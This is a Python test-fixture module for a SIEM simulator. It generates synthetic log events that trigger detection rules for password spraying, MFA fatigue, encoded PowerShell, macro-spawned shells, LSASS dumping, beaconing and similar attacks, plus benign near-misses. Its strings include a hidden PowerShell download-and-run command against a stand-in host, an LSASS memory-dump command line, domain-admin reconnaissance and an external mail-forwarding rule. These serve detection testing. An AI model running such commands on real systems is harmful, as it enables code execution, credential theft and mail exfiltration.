"""Trigger fixtures for the bundled detection rules.

FIXTURES[rule_id](ctx, world, t0) gives the events of the activity a rule looks for, starting at t0, and the entity
values one row of the rule's results must carry. NEAR_MISSES[rule_id] gives activity that looks like it and that the
rule's own conditions must ignore, with a list of entity values no row may carry.
"""
from __future__ import annotations

from collections.abc import Callable
from datetime import datetime, timedelta

from siemsim.actions.admin import group_member_added, log_cleared, service_installed
from siemsim.actions.cloud import cloud_signin, m365_operation
from siemsim.actions.context import SYSTEM, ActionContext
from siemsim.actions.logon import failed_logon, network_logon, rdp_logon
from siemsim.actions.network import local_deny, outbound_session
from siemsim.actions.process import RMM_AGENT, process_access, process_start
from siemsim.activity.it_ops import POWERSHELL, encoded, run_encoded
from siemsim.activity.people import DEFENDER, MFA
from siemsim.formats.event import EventGroup
from siemsim.world.addresses import external_ip, geolocate
from siemsim.world.model import Client, Host, Person, World

Result = tuple[list[EventGroup], dict[str, str]]
Fixture = Callable[[ActionContext, World, datetime], Result]
Misses = tuple[list[EventGroup], list[dict[str, str]]]
FIXTURES: dict[str, Fixture] = {}
NEAR_MISSES: dict[str, Callable[[ActionContext, World, datetime], Misses]] = {}

WINWORD = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
CMD = r"C:\Windows\System32\cmd.exe"
LSASS = r"C:\Windows\system32\lsass.exe"
BAD_PASSWORD, WRONG_PASSWORD = "0xc000006d", "0xc000006a"
MFA_DENIED = 500121
SEC, MIN = timedelta(seconds=1), timedelta(minutes=1)


def fixture(rule_id: str, table: dict = FIXTURES) -> Callable:
    def register(build: Callable) -> Callable:
        table[rule_id] = build
        return build
    return register


def near_miss(rule_id: str) -> Callable:
    return fixture(rule_id, NEAR_MISSES)


def desk(ctx: ActionContext, client: Client) -> tuple[Host, Person]:
    """A workstation that runs Sysmon, and the person it belongs to."""
    host = ctx.rng.choice([h for h in client.hosts if h.kind == "workstation" and h.logs_endpoint and h.primary_user])
    return host, ctx.world.person(host.primary_user)


def session(ctx: ActionContext, host: Host, person: Person, at: datetime):
    return ctx.procs.session_root(host, ctx.windows_user(person), ctx.local_day(at))


def signin(ctx: ActionContext, person: Person, at: datetime, ip: str, **kwargs) -> EventGroup:
    country, city = geolocate(ip)
    return cloud_signin(ctx, person, at, ip, country, city, **kwargs)


def anyone(world: World) -> list[Person]:
    """Every client's people: a wide pool, for rules that look back a week."""
    return [p for c in world.clients for p in c.people]


def abroad(ctx: ActionContext, person: Person) -> str:
    home = geolocate(person.home_ip)[0]
    return external_ip(ctx.rng, country=ctx.rng.choice([c for c in ("NL", "DE", "BR", "IN") if c != home]))


@fixture("win_failed_then_success")
def failed_then_success(ctx: ActionContext, world: World, t0: datetime) -> Result:
    """Guessing one account's password on the exposed server from the internet, until a guess works."""
    mfg, server = world.client("mfg"), world.host("MFG-APP01")
    person, src = ctx.rng.choice(mfg.people), external_ip(ctx.rng, country="NL")
    groups, at = [], t0
    for _ in range(12):
        groups.append(failed_logon(ctx, person.sam, mfg.ad_domain, server, at, src, 3, BAD_PASSWORD, WRONG_PASSWORD))
        at += ctx.rng.uniform(40, 100) * SEC
    groups.append(network_logon(ctx, person.sam, mfg.ad_domain, server, at + MIN, src, None, "NTLM"))
    return groups, {"user": person.sam, "dest": server.name, "src_ip": src}


@near_miss("win_failed_then_success")
def success_before_failures(ctx: ActionContext, world: World, t0: datetime) -> Misses:
    """A drive mapping keeps failing after the person's own logon worked: the success came first."""
    mfg, server = world.client("mfg"), world.host("MFG-FS02")
    host, person = desk(ctx, mfg)
    groups = [network_logon(ctx, person.sam, mfg.ad_domain, server, t0, host.ip, host.name, "Kerberos")]
    for i in range(12):
        groups.append(failed_logon(ctx, person.sam, mfg.ad_domain, server, t0 + (i + 1) * MIN, host.ip, 3,
                                   BAD_PASSWORD, WRONG_PASSWORD))
    return groups, [{"user": person.sam, "dest": server.name}]


@fixture("win_password_spray")
def password_spray(ctx: ActionContext, world: World, t0: datetime) -> Result:
    """One address tries a password against sixteen accounts on the exposed server."""
    mfg, server = world.client("mfg"), world.host("MFG-APP01")
    src = external_ip(ctx.rng, country="NL")
    people = ctx.rng.sample(mfg.people, 16)
    return ([failed_logon(ctx, p.sam, mfg.ad_domain, server, t0 + i * 30 * SEC, src, 3, BAD_PASSWORD, WRONG_PASSWORD)
             for i, p in enumerate(people)], {"src_ip": src, "dest": server.name})


@fixture("entra_password_spray")
def cloud_password_spray(ctx: ActionContext, world: World, t0: datetime) -> Result:
    """One address fails cloud sign-ins with a wrong password for eleven of a client's people."""
    ip = external_ip(ctx.rng, country="NL")
    people = ctx.rng.sample(world.client("law").people, 11)
    return [signin(ctx, p, t0 + i * 90 * SEC, ip, success=False) for i, p in enumerate(people)], {"src_ip": ip}


@fixture("entra_new_country")
def new_country(ctx: ActionContext, world: World, t0: datetime) -> Result:
    """Four sign-ins from home over three days, then one from abroad."""
    person = ctx.rng.choice(anyone(world))
    history = [t0 - timedelta(days=3, hours=2), t0 - timedelta(days=2, hours=5), t0 - timedelta(days=1, hours=1),
               t0 - timedelta(hours=3)]
    groups = [signin(ctx, person, at, person.home_ip, mfa=MFA) for at in history]
    ip = abroad(ctx, person)
    groups.append(signin(ctx, person, t0, ip, mfa=MFA))
    return groups, {"user": person.upn, "src_ip": ip}


@near_miss("entra_new_country")
def familiar_or_too_little_history(ctx: ActionContext, world: World, t0: datetime) -> Misses:
    """Someone signs in from home again after four sign-ins from home; someone else signs in from abroad after only
    two sign-ins from home, too little history to call a country new."""
    regular, newcomer = ctx.rng.sample(anyone(world), 2)
    groups = [signin(ctx, regular, t0 - timedelta(days=d), regular.home_ip, mfa=MFA) for d in (4, 3, 2, 1)]
    groups.append(signin(ctx, regular, t0, regular.home_ip, mfa=MFA))
    groups += [signin(ctx, newcomer, t0 - timedelta(days=d), newcomer.home_ip, mfa=MFA) for d in (2, 1)]
    groups.append(signin(ctx, newcomer, t0 + MIN, abroad(ctx, newcomer), mfa=MFA))
    return groups, [{"user": regular.upn}, {"user": newcomer.upn}]


@fixture("entra_mfa_denied_then_success")
def mfa_fatigue(ctx: ActionContext, world: World, t0: datetime) -> Result:
    """Someone with the password keeps triggering MFA prompts until the person approves one."""
    person = ctx.rng.choice(world.client("nonprofit").people)
    ip = external_ip(ctx.rng, country="NL")
    groups = [signin(ctx, person, t0 + i * 2 * MIN, ip, success=False, error_code=MFA_DENIED, mfa=MFA)
              for i in range(4)]
    groups.append(signin(ctx, person, t0 + 9 * MIN, ip, mfa=MFA))
    return groups, {"user": person.upn, "src_ip": ip}


def _inbox_rule(name: str, forward_to: str) -> dict:
    return {"Parameters": [{"Name": "Name", "Value": name}, {"Name": "ForwardTo", "Value": forward_to},
                           {"Name": "StopProcessingRules", "Value": "True"}]}


@fixture("o365_external_forward_rule")
def external_forward(ctx: ActionContext, world: World, t0: datetime) -> Result:
    """A new inbox rule forwards everything to an outside address."""
    person = ctx.rng.choice(world.client("law").people)
    ip = external_ip(ctx.rng, country="NL")
    rule = _inbox_rule(".", f"{person.sam}.archive@mail-relay.example")
    return [m365_operation(ctx, person, t0, "New-InboxRule", "Exchange", ip, rule)], {"user": person.upn, "src_ip": ip}


@near_miss("o365_external_forward_rule")
def internal_forward(ctx: ActionContext, world: World, t0: datetime) -> Misses:
    """An inbox rule forwards invoices to a colleague in the same company."""
    law = world.client("law")
    person, colleague = ctx.rng.sample(law.people, 2)
    rule = _inbox_rule("Invoices to accounts", colleague.upn.upper())
    return [m365_operation(ctx, person, t0, "New-InboxRule", "Exchange", person.home_ip, rule)], [{"user": person.upn}]


@fixture("ps_encoded_command")
def encoded_command(ctx: ActionContext, world: World, t0: datetime) -> Result:
    """A person's session starts PowerShell with a hidden command, encoded and passed with -e, the shortest form."""
    host, person = desk(ctx, world.client("mfg"))
    script = "IEX (New-Object Net.WebClient).DownloadString('https://cdn-sync.example/u.ps1')"
    command = f"powershell.exe -nop -w hidden -e {encoded(script)}"
    group, _ = process_start(ctx, host, session(ctx, host, person, t0), POWERSHELL, command, t0)
    return [group], {"user": ctx.windows_name(person), "dest": host.name}


@near_miss("ps_encoded_command")
def rmm_encoded_command(ctx: ActionContext, world: World, t0: datetime) -> Misses:
    """The MSP's RMM agent runs an encoded maintenance script, as it does all day: the rule's tuning exclusion."""
    host, _ = desk(ctx, world.client("mfg"))
    script = "Get-Service -Name Spooler | Select-Object Status"
    command = f'"{POWERSHELL}" -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand {encoded(script)}'
    return [run_encoded(ctx, host, SYSTEM, script, command, "System", t0, RMM_AGENT)], [{"dest": host.name}]


@fixture("office_child_shell")
def office_child_shell(ctx: ActionContext, world: World, t0: datetime) -> Result:
    """A downloaded document's macro starts a command shell from Word."""
    host, person = desk(ctx, world.client("mfg"))
    document = rf"C:\Users\{person.sam}\Downloads\Invoice_{ctx.rng.randrange(1000, 9999)}.docm"
    word_group, word = process_start(ctx, host, session(ctx, host, person, t0), WINWORD,
                                     f'"{WINWORD}" /n "{document}" /o ""', t0)
    shell_group, _ = process_start(ctx, host, word, CMD, f'{CMD} /c "whoami /all & net group "Domain Admins" /domain"',
                                   t0 + 4 * SEC)
    return [word_group, shell_group], {"user": ctx.windows_name(person), "dest": host.name}


@fixture("win_service_installed")
def new_service(ctx: ActionContext, world: World, t0: datetime) -> Result:
    """An account installs a service whose program sits in a public folder."""
    mfg, host = world.client("mfg"), world.host("MFG-FS01")
    person = ctx.rng.choice(mfg.people)
    group = service_installed(ctx, host, "UpdateCheckSvc", r"C:\Users\Public\Libraries\updchk.exe",
                              f"{mfg.ad_domain}\\{person.sam}", t0)
    return [group], {"dest": host.name, "user": person.sam}


@fixture("win_admin_group_add")
def admin_group_add(ctx: ActionContext, world: World, t0: datetime) -> Result:
    """An account adds another to Domain Admins."""
    mfg = world.client("mfg")
    dc = ctx.dc(mfg)
    actor, member = ctx.rng.sample(mfg.people, 2)
    group = group_member_added(ctx, actor.sam, mfg.ad_domain, member.sam, "Domain Admins", dc, t0)
    return [group], {"user": actor.sam, "dest": dc.name}


@fixture("win_log_cleared")
def security_log_cleared(ctx: ActionContext, world: World, t0: datetime) -> Result:
    """An account clears a file server's Security log."""
    mfg, host = world.client("mfg"), world.host("MFG-FS01")
    person = ctx.rng.choice(mfg.people)
    return [log_cleared(ctx, host, f"{mfg.ad_domain}\\{person.sam}", t0)], {"user": person.sam, "dest": host.name}


@fixture("lsass_access")
def lsass_dump(ctx: ActionContext, world: World, t0: datetime) -> Result:
    """A tool in a public folder opens LSASS with the rights a memory dump needs."""
    host, person = desk(ctx, world.client("mfg"))
    tool = r"C:\Users\Public\Documents\pd64.exe"
    started, proc = process_start(ctx, host, session(ctx, host, person, t0), tool,
                                  f'"{tool}" -accepteula -ma lsass.exe lsass.dmp', t0, integrity="High")
    return [started, process_access(ctx, host, proc, LSASS, "0x1fffff", t0 + 2 * SEC)], \
        {"dest": host.name, "user": ctx.windows_name(person)}


@near_miss("lsass_access")
def defender_scans_lsass(ctx: ActionContext, world: World, t0: datetime) -> Misses:
    """Microsoft Defender opens LSASS to scan it: on the rule's known-good list."""
    host, _ = desk(ctx, world.client("mfg"))
    return [process_access(ctx, host, ctx.procs.service(host, DEFENDER), LSASS, "0x1410", t0)], [{"dest": host.name}]


@fixture("rdp_from_internet")
def rdp_from_internet(ctx: ActionContext, world: World, t0: datetime) -> Result:
    """A Remote Desktop logon to the exposed server straight from an internet address."""
    mfg, server = world.client("mfg"), world.host("MFG-APP01")
    person, src = ctx.rng.choice(mfg.people), external_ip(ctx.rng, country="NL")
    return [rdp_logon(ctx, person.sam, mfg.ad_domain, server, t0, src)], \
        {"user": person.sam, "dest": server.name, "src_ip": src}


@near_miss("rdp_from_internet")
def rdp_over_vpn(ctx: ActionContext, world: World, t0: datetime) -> Misses:
    """A Remote Desktop logon from a VPN tunnel address, which is private."""
    mfg, server = world.client("mfg"), world.host("MFG-FS02")
    person = ctx.rng.choice(mfg.people)
    return [rdp_logon(ctx, person.sam, mfg.ad_domain, server, t0, "10.212.134.27")], \
        [{"user": person.sam, "dest": server.name}]


@fixture("fw_rare_destination")
def beacon(ctx: ActionContext, world: World, t0: datetime) -> Result:
    """One workstation connects to an address nothing else talks to, every minute and a half."""
    host, _ = desk(ctx, world.client("mfg"))
    dst = external_ip(ctx.rng, kind="hosting")
    groups = [outbound_session(ctx, host, dst, 443, t0 + i * 88 * SEC, sent=ctx.rng.randrange(400, 900),
                               rcvd=ctx.rng.randrange(200, 600), duration=1) for i in range(35)]
    return groups, {"src": host.ip, "dest": dst}


@fixture("fw_port_scan")
def port_scan(ctx: ActionContext, world: World, t0: datetime) -> Result:
    """A workstation probes 65 ports on the firewall's inside address."""
    mfg = world.client("mfg")
    host, _ = desk(ctx, mfg)
    return [local_deny(ctx, mfg, host.ip, list(range(20, 85)), t0)], {"src": host.ip}
